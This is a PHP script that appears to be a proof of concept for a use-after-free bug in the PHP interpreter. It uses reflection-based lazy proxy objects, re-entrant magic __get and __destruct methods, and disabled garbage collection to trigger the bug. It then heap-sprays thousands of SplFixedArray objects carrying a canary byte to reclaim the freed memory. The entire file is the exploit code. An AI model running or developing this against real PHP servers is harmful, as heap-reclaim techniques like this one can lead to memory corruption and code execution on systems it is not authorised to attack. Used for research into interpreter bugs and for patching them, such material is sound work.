<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
$canary_byte = $canary_hex ? ord(hex2bin($canary_hex)) : 0x41;
$spray_arr = [];

class Sprayer {
    public static int $count = 0;
    public function __destruct() {
        if (self::$count >= 20000) return;
        global $canary_byte, $spray_arr;
        for ($i = 0; $i < 500; $i++) {
            $sfa = new SplFixedArray(2);
            $sfa[1] = $canary_byte;
            $spray_arr[] = $sfa;
            self::$count++;
        }
    }
}

class A {
    public $_;
    public function __get($n) {
        global $obj;
        $obj->f ??= $r =& $this->b;
        $sprayer = new Sprayer();
        static $a = $a;
        $ $v = $z;
        $this->$ $v &= $z;
        $this->$ $v &= $obj->$n;
    }
    function __destruct() {
        static $count = 0;
        $count++;
        if ($count > 10) return;
        @var_dump($obj->$name);
        return @$this->x;
    }
}
class B extends A {}

gc_disable();
register_shutdown_function(function() { exit(0); });

$rc = new ReflectionClass(B::class);
$obj = $rc->newLazyProxy(function () { return new A; });
$r = $rc->initializeLazyObject($obj);
@var_dump($r->p);
